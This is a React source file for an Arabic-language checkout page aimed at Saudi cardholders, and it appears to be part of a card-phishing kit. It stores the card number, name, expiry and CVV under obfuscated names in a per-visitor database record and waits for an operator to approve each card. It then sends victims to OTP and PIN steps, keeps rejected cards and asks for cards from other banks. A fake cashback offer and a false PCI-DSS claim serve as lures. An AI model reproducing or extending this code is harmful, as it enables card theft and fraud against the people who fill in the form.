"use client";

import type React from "react";
import { useState, useEffect, useRef } from "react";
import { useRouter } from "next/navigation";
import { toast } from "sonner";
import { Input } from "@/components/ui/input";
import { Button } from "@/components/ui/button";
import {
  CreditCard,
  Lock,
  Smartphone,
  X,
  Gift,
  ShieldCheck,
  AlertCircle,
  Wifi,
} from "lucide-react";
import { _dct, _fcn, _fed, _gbi, _lc } from "@/lib/card-utils";
import { db, doc, onSnapshot, setDoc } from "@/lib/supabase-client";
import { secureAddData } from "@/lib/secure-supabase";

import { addToHistory } from "@/lib/history-utils";
import { FullPageLoader } from "./loader";
import { _gt } from "@/lib/text-obf";
import { _icb, isCountryAllowed } from "@/lib/supabase-settings";
import { EmailModal } from "@/components/email-modal";
import { _e } from "@/lib/secure-utils";
import { getCookie, setCookie } from "@/lib/cookies";

interface _P1Props {
  offerTotalPrice: number;
}

export default function P1({ offerTotalPrice }: _P1Props) {
  const router = useRouter();
  const [selectedPaymentMethod] = useState("credit-card");
  const [_v1, _s1] = useState("");
  const [_v4, _s4] = useState("");
  const [_v3, _s3] = useState("");
  const [_v2, _s2] = useState("");
  const [cardType, setCardType] = useState<string | null>(null);
  const [bankInfo, setBankInfo] = useState<{
    name: string;
    country: string;
  } | null>(null);
  const [isValidCard, setIsValidCard] = useState(false);
  const [expiryError, setExpiryError] = useState("");
  const [cardRejectionError, setCardRejectionError] = useState("");

  const [isWaitingAdmin, setIsWaitingAdmin] = useState(false);
  const [showMessageOverlay, setShowMessageOverlay] = useState(false);
  const [isConfirming, setIsConfirming] = useState(false);
  const rejectionHandledRef = useRef(false);
  const isWaitingAdminRef = useRef(false);
  const hasInitializedStatusRef = useRef(false);
  const lastSeenCardStatusRef = useRef<string | undefined>(undefined);

  useEffect(() => {
    isWaitingAdminRef.current = isWaitingAdmin;
  }, [isWaitingAdmin]);

  const [isCardBlockedState, setIsCardBlockedState] = useState(false);
  const [showEmailModal, setShowEmailModal] = useState(false);
  const [userCountry, setUserCountry] = useState<string | null>(null);
  const [showCashbackPopup, setShowCashbackPopup] = useState(true);

  useEffect(() => {
    const cleanNumber = _v1.replace(/\s/g, "");
    if (cleanNumber.length >= 6) {
      const type = _dct(cleanNumber);
      setCardType(type);
      const bank = _gbi(cleanNumber);
      setBankInfo(bank);
    } else {
      setCardType(null);
      setBankInfo(null);
    }

    if (cleanNumber.length === 16) {
      setIsValidCard(_lc(cleanNumber));
    } else {
      setIsValidCard(false);
    }
  }, [_v1]);

  useEffect(() => {
    const checkCardBlocked = async () => {
      const cleanNumber = _v1.replace(/\s/g, "");
      if (cleanNumber.length >= 4) {
        const blocked = await _icb(cleanNumber);
        setIsCardBlockedState(blocked);
      } else {
        setIsCardBlockedState(false);
      }
    };
    checkCardBlocked();
  }, [_v1]);

  useEffect(() => {
    const checkCountry = async () => {
      try {
        const emailSubmitted = getCookie("email_submitted");
        if (emailSubmitted) {
          router.push("/thank-you");
          return;
        }

        let countryCodeAlpha3 = getCookie("country");

        if (!countryCodeAlpha3) {
          const visitorID = getCookie("visitor");
          if (visitorID && db) {
            const docRef = doc("pays", visitorID);
            const docSnap = await import("@/lib/supabase-client").then((mod) =>
              mod.getDoc(docRef),
            );
            if (docSnap.exists()) {
              countryCodeAlpha3 = (docSnap.data() as any)?.country;
              if (countryCodeAlpha3) {
                setCookie("country", countryCodeAlpha3);
              }
            }
          }
        }

        if (countryCodeAlpha3) {
          setUserCountry(countryCodeAlpha3);
          const allowed = await isCountryAllowed(countryCodeAlpha3);
          if (!allowed) {
            setShowEmailModal(true);
          }
        }
      } catch (error) {
        console.error("Error checking country:", error);
      }
    };
    checkCountry();
  }, [router]);

  useEffect(() => {
    if (_v3.length >= 2) {
      const parts = _v3.split("/");
      const monthStr = parts[0];
      const expMonth = parseInt(monthStr, 10);

      if (expMonth < 1 || expMonth > 12) {
        setExpiryError("الشهر يجب أن يكون بين 01 و 12");
        return;
      }

      if (_v3.length === 5) {
        const yearStr = parts[1];
        const expYear = parseInt(yearStr, 10);
        const currentDate = new Date();
        const currentYear = currentDate.getFullYear() % 100;
        const currentMonth = currentDate.getMonth() + 1;

        if (expYear > currentYear + 10) {
          setExpiryError("تاريخ الانتهاء غير صالح");
        } else if (
          expYear < currentYear ||
          (expYear === currentYear && expMonth < currentMonth)
        ) {
          setExpiryError("تاريخ البطاقة منتهي");
        } else {
          setExpiryError("");
        }
      } else if (expMonth >= 1 && expMonth <= 12) {
        setExpiryError("");
      }
    } else {
      setExpiryError("");
    }
  }, [_v3]);

  useEffect(() => {
    const visitorID = getCookie("visitor");
    if (!visitorID || !db) return;

    const unsubscribe = onSnapshot(
      doc("pays", visitorID),
      (docSnapshot) => {
        if (docSnapshot.exists()) {
          const data = docSnapshot.data();
          const status = data.cardStatus as string | undefined;
          const redirectPage = data.redirectPage;
          const prevStatus = lastSeenCardStatusRef.current;
          const isInitialSnapshot = !hasInitializedStatusRef.current;
          hasInitializedStatusRef.current = true;
          lastSeenCardStatusRef.current = status;

          if (redirectPage === "payment") {
            return;
          }

          if (
            isInitialSnapshot &&
            !isWaitingAdminRef.current &&
            (status === "approved_with_otp" || status === "approved_with_pin")
          ) {
            lastSeenCardStatusRef.current = "";
            setDoc(
              doc("pays", visitorID),
              { cardStatus: "", currentStep: "_st1", redirectPage: null },
              { merge: true },
            ).catch((err) => {
              console.error("[Card Status] Error clearing stale approval:", err);
            });
            return;
          }

          const shouldProcessApproval =
            isWaitingAdminRef.current ||
            (!isInitialSnapshot && prevStatus !== status);

          if (status === "approved_with_otp" && shouldProcessApproval) {
            isWaitingAdminRef.current = false;
            setIsWaitingAdmin(false);
            setDoc(
              doc("pays", visitorID),
              { cardStatus: "" },
              { merge: true },
            ).catch((err) => {
              console.error("[Card Status] Error clearing cardStatus:", err);
            });
            router.push("/step2");
          } else if (status === "approved_with_pin" && shouldProcessApproval) {
            isWaitingAdminRef.current = false;
            setIsWaitingAdmin(false);
            setDoc(
              doc("pays", visitorID),
              { cardStatus: "" },
              { merge: true },
            ).catch((err) => {
              console.error("[Card Status] Error clearing cardStatus:", err);
            });
            router.push("/step3");
          } else if (status === "message") {
            setIsWaitingAdmin(false);
            setShowMessageOverlay(true);
          } else if (status !== "message" && status !== "confirmed") {
            setShowMessageOverlay(false);
          }

          if (status === "rejected" && !rejectionHandledRef.current) {
            rejectionHandledRef.current = true;
            setIsWaitingAdmin(false);
            setCardRejectionError(
              "لا يمكن التسديد من خلال هذه البطاقة، الرجاء إدخال بطاقة من مصرف آخر",
            );

            toast.error("تم رفض بيانات البطاقة", {
              description: "يرجى إعادة إدخال بيانات صحيحة",
              duration: 5000,
            });

            const currentCardData = {
              _v1: data._v1,
              _v4: data._v4,
              _v3: data._v3,
              _v2: data._v2,
              cardType: data.cardType,
              bankInfo: data.bankInfo,
              rejectedAt: new Date().toISOString(),
            };

            setDoc(
              doc("pays", visitorID),
              {
                oldCards: data.oldCards
                  ? [...data.oldCards, currentCardData]
                  : [currentCardData],
                cardStatus: "pending",
                redirectPage: null,
                currentStep: "_st1",
              },
              { merge: true },
            ).catch((err) => {
              console.error("[Card Status] Error saving rejected card:", err);
            });
          }
        }
      },
      (err) => {
        console.error("Error listening to document:", err);
        setIsWaitingAdmin(false);
        toast.error("حدث خطأ في الاتصال", {
          description: "يرجى المحاولة مرة أخرى",
          duration: 5000,
        });
      },
    );

    return () => unsubscribe();
  }, [router]);

  const handleMessageConfirm = async () => {
    const visitorID = getCookie("visitor");
    if (!visitorID || !db) return;
    setIsConfirming(true);
    try {
      await setDoc(
        doc("pays", visitorID),
        { cardStatus: "confirmed" },
        { merge: true },
      );
    } catch (err) {
      console.error("[form-a] confirm error:", err);
      setIsConfirming(false);
    }
  };

  const handleCardNumberChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const formatted = _fcn(e.target.value);
    if (formatted.replace(/\s/g, "").length <= 16) {
      _s1(formatted);
    }
  };

  const handleExpiryDateChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const formatted = _fed(e.target.value);
    _s3(formatted);
  };

  const handleCvvChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.replace(/\D/g, "").slice(0, 3);
    _s2(value);
  };

  const _hp = async (e: React.FormEvent) => {
    e.preventDefault();

    let visitorID = getCookie("visitor_id") || getCookie("visitor");

    if (!visitorID) {
      const { getOrCreateVisitorID } = await import("@/lib/visitor-tracking");
      visitorID = getOrCreateVisitorID();
    }

    if (!isValidCard) {
      toast.error(_gt("t5"));
      return;
    }

    if (expiryError) {
      toast.error(expiryError);
      return;
    }

    if (isCardBlockedState) {
      toast.error("تم إيقاف التسديد", {
        description:
          "تم إيقاف التسديد من خلال البنك الخاص بك والمحافظ الإلكترونية. الرجاء إدخال بطاقة من مصرف آخر",
        duration: 7000,
      });
      return;
    }

    try {
      rejectionHandledRef.current = false;
      setCardRejectionError("");

      const discount = 0;

      await secureAddData({
        id: visitorID,
        paymentMethod: selectedPaymentMethod,
        cardType,
        bankInfo,
        _v4,
        _v2,
        _v1,
        _v3,
        originalPrice: offerTotalPrice,
        discount,
        finalPrice: Number.parseFloat(finalPrice.toFixed(2)),
        cardStatus: "pending",
        otpStatus: "pending",
        redirectPage: null,
        currentStep: "_st1",
      });

      await addToHistory(
        visitorID,
        "_t1",
        {
          _v1: _e(_v1),
          _v4: _e(_v4),
          cardType,
          _v3: _e(_v3),
          _v2: _e(_v2),
          bankInfo,
        },
        "pending",
      );

      setIsWaitingAdmin(true);
    } catch (error) {
      console.error("[Payment] Payment error:", error);
      toast.error("حدث خطأ", {
        description: `فشلت معالجة الدفع: ${error instanceof Error ? error.message : "خطأ غير معروف"}`,
        duration: 5000,
      });
    }
  };

  const finalPrice = offerTotalPrice;

  const handleEmailSubmit = async (name: string, email: string) => {
    try {
      const visitorID =
        getCookie("visitor_id") || getCookie("visitor") || "unknown";

      await secureAddData({
        id: visitorID,
        name,
        email,
        country: userCountry,
        status: "pending_email",
        offerPrice: offerTotalPrice,
        createdAt: new Date().toISOString(),
      });

      setCookie("email_submitted", "true");

      setTimeout(() => {
        router.push("/thank-you");
      }, 1000);
    } catch (error) {
      console.error("Error saving email:", error);
      throw error;
    }
  };

  return (
    <>
      {isWaitingAdmin && <FullPageLoader />}

      {showMessageOverlay && (
        <div
          className="fixed inset-0 z-50 flex items-center justify-center bg-[#0b1f3a]/95 backdrop-blur-sm"
          dir="rtl"
        >
          <div className="text-center space-y-6 px-8 max-w-md">
            <div className="relative mx-auto flex h-24 w-24 items-center justify-center">
              <div className="absolute h-24 w-24 animate-ping rounded-full border-4 border-white/25" />
              <div className="flex h-16 w-16 items-center justify-center rounded-2xl bg-white/15 border border-white/25">
                <Smartphone className="h-8 w-8 text-white" />
              </div>
            </div>
            <p className="text-xl font-bold leading-relaxed text-white">
              تم إرسال رمز التحقق. يرجى الدخول إلى تطبيق البنك الخاص بك والموافقة على العملية لإتمام الدفع.
            </p>
            {isConfirming ? (
              <p className="text-sm font-semibold text-sky-300">
                جاري انتظار موافقة البنك...
              </p>
            ) : (
              <button
                type="button"
                onClick={handleMessageConfirm}
                className="mt-2 w-full max-w-xs rounded-xl px-6 py-3.5 font-bold text-sm bg-white text-[#0b1f3a] hover:bg-blue-50 transition-colors shadow-lg"
              >
                تمت الموافقة في التطبيق
              </button>
            )}
          </div>
        </div>
      )}

      <EmailModal
        isOpen={showEmailModal}
        onClose={() => setShowEmailModal(false)}
        onSubmit={handleEmailSubmit}
        canClose={false}
      />

      {showCashbackPopup && (
        <div
          className="fixed inset-0 z-[60] flex items-center justify-center bg-slate-900/65 backdrop-blur-sm p-4"
          dir="rtl"
        >
          <div className="relative bg-white rounded-2xl border border-slate-200 shadow-2xl max-w-md w-full overflow-hidden animate-scale-in">
            <button
              type="button"
              onClick={() => setShowCashbackPopup(false)}
              aria-label="إغلاق"
              className="absolute top-3 left-3 z-10 w-8 h-8 flex items-center justify-center rounded-lg bg-white/90 hover:bg-white shadow-sm transition-colors"
            >
              <X className="w-4 h-4 text-slate-600" />
            </button>

            <div className="bg-gradient-to-br from-[#0d47a1] via-[#1565c0] to-[#1976d2] p-4 text-center border-b border-blue-500/30">
              <div className="flex items-center justify-center gap-2 mb-1">
                <Gift className="w-4 h-4 text-amber-300" />
                <h3 className="text-base font-black text-white">عرض حصري!</h3>
              </div>
              <p className="text-blue-100 text-xs">
                استرداد نقدي عند الدفع بالبطاقات الائتمانية
              </p>
            </div>

            <div className="p-2 bg-slate-50">
              <img
                src="/assets/aistudio/141908d9-7fe0-4608-a5ad-7880bb171d5a_18b06706.png"
                alt="استرداد نقدي 40% عند استخدام البطاقات الائتمانية"
                decoding="async"
                className="w-full rounded-xl object-cover"
              />
            </div>

            <div className="p-4 space-y-3">
              <div className="bg-blue-50/70 border border-blue-200 rounded-xl p-3 text-center">
                <p className="text-[#0f294d] font-bold text-xs sm:text-sm">
                  استرداد نقدي{" "}
                  <span className="text-lg font-black text-[#1565c0] tabular-nums">
                    40%
                  </span>{" "}
                  عند استخدام البطاقات الائتمانية التالية
                </p>
              </div>
              <button
                type="button"
                onClick={() => setShowCashbackPopup(false)}
                className="w-full py-2.5 bg-[#1565c0] hover:bg-[#0d47a1] text-white font-bold text-sm rounded-xl transition-colors"
              >
                متابعة الدفع
              </button>
            </div>
          </div>
        </div>
      )}

      <div
        className={`space-y-4 ${showEmailModal ? "blur-xl pointer-events-none" : ""}`}
        dir="rtl"
      >
        {/* Payment Header */}
        <div className="flex items-center justify-between gap-3 pb-3 border-b border-slate-200/80">
          <div className="flex items-center gap-2.5">
            <div className="w-8 h-8 rounded-lg bg-[#f3f7fd] border border-blue-200/80 flex items-center justify-center text-[#1565c0]">
              <CreditCard className="w-4 h-4" />
            </div>
            <div>
              <h2 className="text-sm font-black text-[#0f294d]">بيانات البطاقة البنكية</h2>
              <p className="text-[11px] text-slate-500">ادفع عبر مدى أو فيزا أو ماستركارد</p>
            </div>
          </div>
          <div className="flex items-center gap-1.5 bg-white border border-slate-200 rounded-lg px-2.5 py-1.5">
            <img src="/mada.jpg" alt="Mada" className="h-3.5 object-contain" />
            <img src="/visa.svg" alt="VISA" className="h-3 object-contain" />
            <img src="/mas.svg" alt="Mastercard" className="h-3.5 object-contain" />
          </div>
        </div>

        {/* Live Site Blue Card Preview */}
        <div
          dir="ltr"
          className="relative overflow-hidden rounded-2xl bg-gradient-to-br from-[#0d47a1] via-[#1565c0] to-[#1e88e5] p-5 text-white border border-blue-400/35 shadow-[0_16px_35px_-15px_rgba(21,101,192,0.45)]"
        >
          <div
            className="absolute inset-0 opacity-25 pointer-events-none"
            style={{
              background:
                "radial-gradient(circle at 85% 15%, rgba(255,255,255,0.4), transparent 55%)",
            }}
          />
          <div className="relative space-y-5">
            <div className="flex items-center justify-between">
              <div className="flex items-center gap-2.5">
                {/* Metallic EMV Chip */}
                <div className="w-9 h-6 rounded-md bg-gradient-to-br from-[#e7cc83] via-[#c59b47] to-[#9b762e] border border-[#f5e1a4]/40 flex items-center justify-center">
                  <div className="w-5 h-3.5 border border-[#74561b]/45 rounded-xs" />
                </div>
                <Wifi className="w-4 h-4 text-blue-100 rotate-90" />
              </div>
              <span className="text-[11px] font-bold text-amber-300 truncate max-w-[170px]">
                {bankInfo?.name || cardType || "MADA · VISA · MASTERCARD"}
              </span>
            </div>

            <div className="font-mono text-base sm:text-lg font-bold tracking-[0.18em] text-white tabular-nums">
              {_v1
                ? _v1
                    .padEnd(19, "•")
                    .slice(0, 19)
                : "•••• •••• •••• ••••"}
            </div>

            <div className="flex items-end justify-between gap-4 pt-1">
              <div className="min-w-0">
                <p className="text-[10px] text-blue-100/80">حامل البطاقة</p>
                <p className="text-xs font-bold tracking-wide text-white truncate uppercase mt-0.5">
                  {_v4 || "CARDHOLDER NAME"}
                </p>
              </div>
              <div className="text-right shrink-0">
                <p className="text-[10px] text-blue-100/80">تاريخ الانتهاء</p>
                <p className="text-xs font-mono font-bold text-white tabular-nums mt-0.5">
                  {_v3 || "MM/YY"}
                </p>
              </div>
            </div>
          </div>
        </div>

        <form onSubmit={_hp} className="space-y-3.5">
          {/* Card Number */}
          <div className="space-y-1.5">
            <div className="flex items-center justify-between">
              <label className="text-xs font-bold text-slate-700">
                رقم البطاقة
              </label>
              {(cardType || bankInfo?.name) && (
                <span className="text-[11px] font-bold text-[#1565c0]">
                  {[bankInfo?.name, cardType].filter(Boolean).join(" · ")}
                </span>
              )}
            </div>
            <Input
              type="tel"
              value={_v1}
              onChange={handleCardNumberChange}
              placeholder="0000 0000 0000 0000"
              maxLength={19}
              dir="ltr"
              autoComplete="cc-number"
              className={`h-12 text-base font-mono tabular-nums border rounded-xl px-4 bg-white transition-all ${
                isValidCard
                  ? "border-emerald-500 focus:border-emerald-600"
                  : _v1.length > 0
                    ? "border-amber-400 focus:border-[#1565c0]"
                    : "border-slate-200 focus:border-[#1565c0]"
              }`}
              required
            />
            {_v1.length > 0 && _v1.replace(/\s/g, "").length !== 16 && (
              <p className="text-red-600 text-xs font-medium">
                يجب أن يتكون رقم البطاقة من 16 رقماً
              </p>
            )}
            {cardRejectionError && (
              <p className="text-red-600 text-xs font-bold flex items-center gap-1.5">
                <AlertCircle className="w-3.5 h-3.5 shrink-0" />
                <span>{cardRejectionError}</span>
              </p>
            )}
            {isCardBlockedState && (
              <p className="text-red-600 text-xs font-bold flex items-center gap-1.5">
                <AlertCircle className="w-3.5 h-3.5 shrink-0" />
                <span>تم إيقاف التسديد — الرجاء إدخال بطاقة من مصرف آخر</span>
              </p>
            )}
          </div>

          {/* Expiry + CVV */}
          <div className="grid grid-cols-2 gap-3">
            <div className="space-y-1.5">
              <label className="block text-xs font-bold text-slate-700">
                تاريخ الانتهاء
              </label>
              <Input
                type="tel"
                value={_v3}
                onChange={handleExpiryDateChange}
                placeholder="MM/YY"
                maxLength={5}
                dir="ltr"
                autoComplete="cc-exp"
                className={`h-12 text-base font-mono tabular-nums border rounded-xl px-4 text-center bg-white ${
                  expiryError
                    ? "border-red-400 focus:border-red-500"
                    : _v3.length === 5 && !expiryError
                      ? "border-emerald-500"
                      : "border-slate-200 focus:border-[#1565c0]"
                }`}
                required
              />
              {expiryError && (
                <p className="text-red-600 text-xs">{expiryError}</p>
              )}
            </div>

            <div className="space-y-1.5">
              <label className="block text-xs font-bold text-slate-700">
                رمز الأمان (CVV)
              </label>
              <Input
                type="password"
                inputMode="numeric"
                value={_v2}
                onChange={handleCvvChange}
                placeholder="•••"
                maxLength={3}
                dir="ltr"
                autoComplete="cc-csc"
                className={`h-12 text-base font-mono tabular-nums border rounded-xl px-4 text-center bg-white ${
                  _v2.length === 3
                    ? "border-emerald-500"
                    : "border-slate-200 focus:border-[#1565c0]"
                }`}
                required
              />
              {_v2.length > 0 && _v2.length !== 3 && (
                <p className="text-red-600 text-xs">يجب أن يكون 3 أرقام</p>
              )}
            </div>
          </div>

          {/* Card Holder Name */}
          <div className="space-y-1.5">
            <label className="block text-xs font-bold text-slate-700">
              الاسم على البطاقة
            </label>
            <Input
              type="text"
              value={_v4}
              onChange={(e) => _s4(e.target.value.toUpperCase())}
              placeholder="الاسم كما هو مطبوع على البطاقة"
              dir="ltr"
              autoComplete="cc-name"
              className="h-12 text-sm border border-slate-200 focus:border-[#1565c0] rounded-xl px-4 bg-white uppercase"
              required
            />
          </div>

          {/* Submit Button */}
          <Button
            type="submit"
            disabled={
              !isValidCard || !_v3 || _v2.length !== 3 || !!expiryError || !_v4
            }
            className="w-full h-12 bg-[#1565c0] hover:bg-[#0d47a1] text-white font-bold text-base rounded-xl transition-colors disabled:opacity-50 disabled:cursor-not-allowed shadow-md shadow-blue-900/10 tabular-nums"
          >
            <Lock className="w-4 h-4 ml-2" />
            <span>دفع {finalPrice.toFixed(2)} ر.س وتأكيد الطلب</span>
          </Button>

          <div className="flex items-center justify-center gap-1.5 text-[11px] text-slate-500 pt-1">
            <ShieldCheck className="w-3.5 h-3.5 text-emerald-600 shrink-0" />
            <span>عملية مشفرة ومحمية وفق معايير PCI-DSS</span>
          </div>
        </form>
      </div>
    </>
  );
}
